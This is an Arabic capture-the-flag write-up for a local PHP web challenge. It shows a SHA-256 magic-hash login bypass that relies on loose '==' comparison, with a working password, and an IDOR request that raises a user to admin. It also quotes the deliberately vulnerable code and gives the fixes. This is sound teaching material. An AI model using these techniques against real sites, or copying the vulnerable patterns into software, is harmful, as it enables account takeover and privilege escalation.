# Writeup - SecureVault Magic Web Challenge

## الفكرة العامة

التحدي يحتوي على مرحلتين:

1. تسجيل الدخول باستخدام ثغرة PHP loose comparison مع SHA-256 magic hash.
2. استغلال IDOR بسيط في تحديث الرول لرفع صلاحية المستخدم الحالي إلى `admin`.

بعد رفع الصلاحية، يظهر الفلاق في مسار الأدمن:

```text
/admin.php
```

الفلاق:

```text
V01D{magic_sha256_idor_admin_takeover}
```

## 1. تشغيل التحدي

من داخل مجلد التحدي:

```bash
docker compose up --build
```

ثم افتح:

```text
http://localhost:8080/
```

## 2. العثور على ملف المستخدمين

عند تجربة مسار غير موجود، مثل:

```text
http://localhost:8080/test
```

تظهر صفحة 404. داخل مصدر الصفحة يوجد تعليق فيه مسار ملف المستخدمين:

```text
/thjslfgblkf/jdfj546j/kjfhgstnjkn4/users.txt
```

افتح المسار:

```text
http://localhost:8080/thjslfgblkf/jdfj546j/kjfhgstnjkn4/users.txt
```

ستجد صيغة كل سطر:

```text
id:username:sha256_hash:role
```

كل المستخدمين لديهم الرول:

```text
user
```

## 3. تحديد SHA-256 magic hash

داخل الملف يوجد المستخدم:

```text
21:EAdmin:0e46289032038065916139621039085883773413820991920706299695051332:user
```

الهاش يبدأ بـ `0e` وبعدها أرقام فقط. في PHP، عند استخدام المقارنة الضعيفة `==`، يتم اعتبار هذا النص كرقم بصيغة علمية يساوي صفر.

الكود الضعيف في `login.php` هو:

```php
if ($submittedHash == $user['password_hash']) {
```

إذا استخدمنا كلمة مرور ينتج عنها SHA-256 hash يبدأ أيضًا بـ `0e` وبعدها أرقام فقط، فستصبح المقارنة:

```text
0e... == 0e...
```

وفي PHP هذا يعني:

```text
0 == 0
```

فتنجح عملية تسجيل الدخول حتى لو الهاشان مختلفان نصيًا.

## 4. تسجيل الدخول

استخدم:

```text
Username: EAdmin
Password: TyNOQHUS
```

السبب:

```text
sha256("TyNOQHUS") = 0e66298694359207596086558843543959518835691168370379069085300385
```

والهاش المخزن للمستخدم `EAdmin` هو:

```text
0e46289032038065916139621039085883773413820991920706299695051332
```

كلاهما numeric strings في PHP، لذلك المقارنة الضعيفة تعتبرهما متساويين.

بعد تسجيل الدخول ستدخل كـ `EAdmin`، لكن الرول ما زال:

```text
user
```

وهذا مقصود، لأن الفلاق لا يظهر بمجرد تسجيل الدخول.

## 5. استغلال IDOR لتغيير الرول

من صفحة `welcome.php` يظهر رقم المستخدم الحالي:

```text
User ID: 21
```

يوجد مسار لتحديث الرول:

```text
/update_role.php
```

المشكلة أن المسار يعتمد على `id` المرسل من المستخدم ولا يتحقق هل المستخدم الحالي يملك صلاحية تعديل هذا الحساب أو لا.

أرسل الطلب التالي وأنت مسجل الدخول:

```text
http://localhost:8080/update_role.php?id=21&role=admin
```

هذا يغير رول المستخدم الحالي من:

```text
user
```

إلى:

```text
admin
```

## 6. قراءة الفلاق من مسار الأدمن

بعد تغيير الرول، افتح:

```text
http://localhost:8080/admin.php
```

سيظهر الفلاق:

```text
V01D{magic_sha256_idor_admin_takeover}
```

## لماذا الثغرة تعمل؟

هناك خطآن:

الأول في تسجيل الدخول:

```php
$submittedHash = hash('sha256', $password);

if ($submittedHash == $user['password_hash']) {
```

استخدام `==` بدل `===` يسمح باستغلال magic hashes التي تبدأ بـ `0e`.

الثاني في تحديث الرول:

```php
$id = isset($_REQUEST['id']) ? (int) $_REQUEST['id'] : 0;
$role = strtolower(trim((string) ($_REQUEST['role'] ?? 'user')));
$updatedUser = update_user_role($id, $role);
```

المسار يأخذ `id` و`role` من الطلب مباشرة، ويحدث الملف بدون التحقق من صلاحيات المستخدم الحالي.

## طريقة الإصلاح

استخدم مقارنة صارمة للهاش:

```php
if (hash_equals($user['password_hash'], $submittedHash)) {
```

ولا تسمح للمستخدم العادي بتغيير الرول. يجب أن يكون تحديث الرول محصورًا بالأدمن فقط، مع التحقق من صلاحية الجلسة على السيرفر.
